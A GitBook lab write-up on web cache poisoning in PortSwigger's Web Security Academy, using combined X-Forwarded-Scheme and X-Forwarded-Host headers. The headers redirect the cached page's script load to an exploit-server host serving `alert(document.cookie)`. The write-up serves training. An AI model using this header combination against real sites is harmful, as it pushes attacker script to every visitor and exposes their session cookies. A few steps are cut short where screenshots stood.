---
title: "Cache Poisoning with Multiple Headers | PortSwigger"
description: >-
  Cache Poisoning with Multiple Headers notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: face-woozy
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cache Poisoning with Multiple Headers

### Web Cache Poisoning with Multiple Headers

{% embed URL="https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-cache-poisoning-with-multiple-headers" %}

This lab presents a vulnerability to poisoning the exploitable web cache only by combining several HTTP headers. /
A user visits the home page about once a minute. /
The target is to poison the cache so that the response in the victim's browser triggers `alert(document.cookie)`.

**Initial analysis**

* Interception of the request to the site root (`/`).
* The answer seems cached and reused for the following visitors.

<figure><img src="../../.gitbook/assets/{0F64DF9A-07F8-4601-BC70-7AFE443A1B12}.png" alt=""><figcaption></figcaption></figure>

**Discovered exploitable headers**

* Use of extension **Param Miner** to guess unindexed headers.

<figure><img src="../../.gitbook/assets/{A8EF8A34-8BF4-4542-AC47-69A01DF4B1DD}.png" alt=""><figcaption></figcaption></figure>

* The tool detects the header **`X-Forwarded-Scheme`**.

<figure><img src="../../.gitbook/assets/{7C3850DE-C0EE-4358-BB2E-E2E6E02221D7}.png" alt=""><figcaption></figcaption></figure>

**`X-Forwarded-Scheme` Test**

* This header indicates whether the query is treated as coming from HTTP or HTTPS.
* Sending:

```http
X-Forwarded-Scheme: http
```

* The site tries to behave as if it was served in HTTP.

<figure><img src="../../.gitbook/assets/{F21A17E2-5562-4620-A0DB-2B037F9BFB91}.png" alt=""><figcaption></figcaption></figure>

This causes malfunction and resources are no longer loaded properly due to incorrect redirections.

<figure><img src="../../.gitbook/assets/{FE596C33-DFDA-4177-A682-6F25A527807D}.png" alt=""><figcaption></figcaption></figure>

**Add a second header: `X-Forwarded-Host`**

```http
X-Forwarded-Host: test.com
```

* The site then tries to load its resources from this area.

<figure><img src="../../.gitbook/assets/{C10DBE35-F253-4C64-BD92-F618F8A55176}.png" alt=""><figcaption></figcaption></figure>

The loading of the JavaScript file includes:

This script is executed automatically when loading the page.

<figure><img src="../../.gitbook/assets/{DBD08CC4-ACD7-484C-8FFD-4C16D9108FD6}.png" alt=""><figcaption></figcaption></figure>

**Operation with Exploit Server**

* The goal is to force the loading of the JavaScript file from the Exploit Server.

```http
X-Forwarded-Scheme: http
X-Forwarded-Host: exploit-0a3a002204e750ae80a9206c011700a8.exploit-server.net/exploit
```

On the exploit server:

* Create a file accessible to URL:

File Content:

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{AE1EF4E2-4894-4B50-ACB5-A5478E992741}.png" alt=""><figcaption></figcaption></figure>

**Result**

* The home page now loads the JavaScript script from the Exploit Server.

<figure><img src="../../.gitbook/assets/{859D4763-5D46-4276-AC29-CCCAA35BC9A9}.png" alt=""><figcaption></figcaption></figure>

* The poisoned response is hidden.
* When a user visits the page, the script runs automatically.
* An alert displaying `document.cookie` appears in the victim's browser.

<figure><img src="../../.gitbook/assets/{24DB66DC-4961-4D76-B44E-5B70F3D33113}.png" alt="" width="427"><figcaption></figcaption></figure>
